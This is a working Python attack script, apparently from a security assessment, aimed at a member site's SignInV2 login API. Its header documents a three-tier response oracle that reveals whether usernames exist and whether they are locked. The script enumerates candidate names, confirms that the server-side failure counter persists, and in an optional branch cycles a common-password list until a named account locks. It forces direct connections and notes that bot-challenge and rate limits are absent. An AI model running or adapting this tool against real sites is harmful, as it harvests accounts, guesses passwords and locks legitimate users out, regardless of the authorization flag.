#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MemberSite 品牌站（Next.js middleware 前置 + ASP.NET Core 风格后端）
POST /api/Site/SignInV2 —— 账号存在性三档 oracle + 15 次失败「账号锁定型 DoS」探针

=========================== 判据速查（三档零交叉） ===========================
请求（唯一形状，缺一不可）：
  POST https://<brand-host>/api/Site/SignInV2?cb=<10位随机> HTTP/2
  Content-Type: application/json
  x-site-id: <站点id>            # 本族实例实测为 101；缺省时部分路由走不到控制器
  Origin: https://<brand-host>
  body: {"userName":"<name>","userpwd":"<base64(明文口令)>"}

  档1 用户名不存在      → 200 / 226B / errorCode 1101
      {"data":null,"errorCode":1101,
       "message":"Login failed, Username/ Password is wrong or Username does not exist."}
      ★ 阴性档：不存在名永不产生失败计数（8 个全新随机名 8/8 落此档）

  档2 存在且未锁        → 200 / 354B / errorCode 1104（data 内 loginErrorCount 为服务端持久计数）
      {"data":{"twoFactorAuthenticationStatus":0,"email":null,"userName":null,
               "token":null,"authToken":null,"loginErrorCount":N},
       "errorCode":1104,
       "message":"Login failed. N failed attempts.\nYour account will be locked after 15 failed attempts."}
      ★ 判真：同一账号连发 N 次，loginErrorCount 必须严格单调递增（1→2→3→4），
        证明计数绑在账号记录上，而不是请求内临时值（排除假阳性）

  档3 存在但已锁        → 200 / 226B / errorCode 1102
      {"data":null,"errorCode":1102,
       "message":"Your account is locked; please contact 24/7 customer service, thanks!"}

  锁定阈值：第 15 次失败当发即锁，回显
      {"errorCode":1104,"message":"Account locked due to 15 failed attempts."}
  此后任意口令恒 1102，实测 7 次后续请求内未自动解除。

============================== 信道与假阴性排除 ==============================
- 必须直连：curl --noproxy '*' / requests trust_env=False / 裸 TCP 通道。
  会改写响应的录制代理会让三档长度同形（甚至边缘自答 200），直接产出假结论。
- 回源自证：响应头 x-middleware-rewrite: http://<内部 svc>.api/api/Site/SignInV2
  出现该头 = 真正落到后端控制器，而非 CDN 边缘兜底。
- 控制组（同批必做）：POST /api/Site/GetIpCountry?cb=<随机>  → 200/335B/errorCode 0
  {"data":{"isAccess":false,"code":"US","forbidden":true,...},"errorCode":0}
  控制组正常而 SignInV2 三档分叉，才能排除「信道故障 / 统一拦截层伪造 200」。
- 与挑战门区分：登录族其它路由（如 /api/AccountStrict/GetCustProfile）可能回
  401/196B/errorCode 114 + x-auth-error: true（PerimeterX 挑战门）。
  SignInV2 实测不在该门内（无 114、无 Set-Cookie、20 连发无 429/验证码）。

==================== 易误判旁证：ForgetPwdV2 不可作 oracle ====================
同站 POST /api/Site/ForgetPwdV2 看似也能判账号存在，但实测不可靠（60 候选实测）：
  errorCode 8    = "Username or email is incorrect" → 不存在（48/60，14 个纯随机串全落此档）
  errorCode 9000 = 重置流程内部异常 → 12/60
  ★ 关键：9000 是弱代理，纯随机串同样会回 9000 → 不能据此判"账号存在"。
  唯一可靠判据仍只有 SignInV2 的 1101/1102/1104 三分。

=============================== 用法 ========================================
# 只读枚举（安全，默认）：随机基线 + 候选名三档判定 + 计数单调性回归
python3 signinv2_probe.py --host https://<brand-host> --site-id 101 \
    --names admin,administrator,player,master

# 阈值验证（破坏性：会把目标账号真实锁死，必须显式授权才允许）
python3 signinv2_probe.py --host https://<brand-host> --site-id 101 \
    --lock-test <已确认存在的账号> --i-am-authorized

安全声明：--lock-test 会写入 15 次真实失败，锁定后需人工客服解锁。
只允许在任务明确授权的可用性验证中使用，默认分支不做任何锁定动作。
"""

import argparse
import base64
import json
import random
import string
import time
import urllib.error
import urllib.request

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

TIERS = {1101: "NOT_EXIST", 1104: "EXISTS_UNLOCKED", 1102: "EXISTS_LOCKED"}

COMMON_PASSWORDS = [
    "password", "123456", "admin", "thailand", "12345678", "qwerty",
    "abc123", "password1", "123456789", "111111", "1234", "12345",
    "000000", "admin123", "Test1234!", "Thailand1", "1234567890",
    "password123", "Qwerty123", "P@ssw0rd",
]


def rand_name(n=10):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def opener():
    # 强制直连：忽略环境中的 HTTP(S)_PROXY，避免录制/改写代理造成全阴性
    return urllib.request.build_opener(urllib.request.ProxyHandler({}))


def post_json(host, path, site_id, body, timeout=20):
    url = host.rstrip("/") + path
    data = json.dumps(body).encode()
    req = urllib.request.Request(
        url, data=data, method="POST",
        headers={
            "Content-Type": "application/json",
            "x-site-id": str(site_id),
            "Origin": host.rstrip("/"),
            "User-Agent": UA,
        },
    )
    t0 = time.time()
    try:
        with opener().open(req, timeout=timeout) as r:
            raw, status = r.read(), r.status
            hdrs = {k.lower(): v for k, v in r.getheaders()}
    except urllib.error.HTTPError as e:
        raw, status = e.read(), e.code
        hdrs = {k.lower(): v for k, v in e.headers.items()}
    except Exception as e:  # 网络层失败 → 不吞，明确报出来
        raise SystemExit("[-] 请求失败（信道问题？换直连/换出口重试）: %r" % (e,))
    dt = int((time.time() - t0) * 1000)
    try:
        j = json.loads(raw or b"{}")
    except Exception:
        j = {}
    code = j.get("errorCode")
    d = j.get("data")
    return {
        "http": status,
        "len": len(raw),
        "ms": dt,
        "errorCode": code,
        "tier": TIERS.get(code, "OTHER(%s)" % code),
        "loginErrorCount": d.get("loginErrorCount") if isinstance(d, dict) else None,
        "message": (j.get("message") or "").replace("\n", " / "),
        "origin": hdrs.get("x-middleware-rewrite", ""),
        "raw": raw.decode("utf-8", "replace"),
    }


def signin(host, site_id, user, password):
    return post_json(host, "/api/Site/SignInV2?cb=%s" % rand_name(10), site_id,
                     {"userName": user, "userpwd": base64.b64encode(password.encode()).decode()})


def show(tag, user, r):
    print("[%s] user=%-18s http=%s len=%sB %sms errorCode=%s tier=%s count=%s"
          % (tag, user, r["http"], r["len"], r["ms"], r["errorCode"], r["tier"], r["loginErrorCount"]))
    if r["message"]:
        print("      msg: %s" % r["message"])
    if r["origin"]:
        print("      origin: %s" % r["origin"])


def main():
    ap = argparse.ArgumentParser(description="MemberSite /api/Site/SignInV2 account-enum + lockout probe")
    ap.add_argument("--host", required=True, help="https://<brand-host>")
    ap.add_argument("--site-id", default="101")
    ap.add_argument("--names", default="admin,administrator,support,test,player,master")
    ap.add_argument("--random-baseline", type=int, default=5, help="随机名阴性对照发数")
    ap.add_argument("--repeats", type=int, default=4, help="对首个存在账号重复发数（验计数单调）")
    ap.add_argument("--lock-test", default=None, help="破坏性：对指定账号验 15 次锁定阈值")
    ap.add_argument("--i-am-authorized", action="store_true")
    ap.add_argument("--delay", type=float, default=1.5, help="串行间隔秒")
    args = ap.parse_args()

    host = args.host
    print("[*] target=%s site-id=%s" % (host, args.site_id))

    # ---------- 0) 控制组：信道与后端健康 ----------
    ctl = post_json(host, "/api/Site/GetIpCountry?cb=%s" % rand_name(10), args.site_id, {})
    print("[0] control GetIpCountry http=%s len=%sB errorCode=%s"
          % (ctl["http"], ctl["len"], ctl["errorCode"]))
    if ctl["errorCode"] != 0:
        print("[!] 控制组异常 → 先解决信道/地域/边缘拦截，别急着下结论")

    # ---------- 1) 随机名阴性基线：应 100% 落 1101 ----------
    print("\n[1] 随机名阴性基线（应全落 1101，且永不产生计数）")
    base_ok = 0
    for _ in range(args.random_baseline):
        nm = rand_name()
        r = signin(host, args.site_id, nm, "Test1234!")
        show("baseline", nm, r)
        base_ok += (r["errorCode"] == 1101)
        time.sleep(args.delay)
    print("[1] 1101 命中 %d/%d" % (base_ok, args.random_baseline))

    # ---------- 2) 候选名三档判定 ----------
    print("\n[2] 候选账号存在性判定")
    found = []
    for nm in [x.strip() for x in args.names.split(",") if x.strip()]:
        r = signin(host, args.site_id, nm, "Test1234!")
        show("enum", nm, r)
        if r["tier"] == "EXISTS_UNLOCKED":
            found.append(nm)
        time.sleep(args.delay)

    # ---------- 3) 计数单调性：证明 loginErrorCount 是服务端持久值 ----------
    if found and args.repeats > 1:
        target = found[0]
        print("\n[3] 计数单调性回归（target=%s，连发 %d 次；本就存在账号计数会真实 +N）"
              % (target, args.repeats))
        seq = []
        for i in range(args.repeats):
            r = signin(host, args.site_id, target, "Test1234!")
            show("counter", target, r)
            if r["loginErrorCount"] is not None:
                seq.append(r["loginErrorCount"])
            time.sleep(args.delay)
        mono = all(b == a + 1 for a, b in zip(seq, seq[1:])) and len(seq) > 1
        print("[3] loginErrorCount=%s monotonic=%s → %s"
              % (seq, mono, "真·账号级持久计数，oracle 成立" if mono else "非单调/为临时值，本条判据不成立"))

    # ---------- 4) 锁定阈值（破坏性，需显式授权） ----------
    if args.lock_test:
        if not args.i_am_authorized:
            print("\n[!] --lock-test 需要同时加 --i-am-authorized（会真实锁死目标账号），已跳过")
            return
        print("\n[4] 锁定阈值验证 target=%s（破坏性，串行，遇 1102 即停）" % args.lock_test)
        for i, pwd in enumerate(COMMON_PASSWORDS, 1):
            r = signin(host, args.site_id, args.lock_test, pwd)
            show("lock#%02d" % i, args.lock_test, r)
            if r["tier"] == "EXISTS_LOCKED":
                print("[4] 第 %d 发即 1102：锁定成立；继续发 3 发确认未自动解除" % i)
                for k in range(3):
                    time.sleep(args.delay)
                    show("post-lock#%d" % (k + 1), args.lock_test,
                         signin(host, args.site_id, args.lock_test, "Test1234!"))
                break
            time.sleep(args.delay)
        else:
            print("[4] 20 发未锁 → 该站阈值/实现与本条不同，需重新标定")

    print("\n[*] 判读：随机基线全 1101 + 目标名 1104 且计数单调 +（可选）15 发即锁 = 两条结论同时成立")


if __name__ == "__main__":
    main()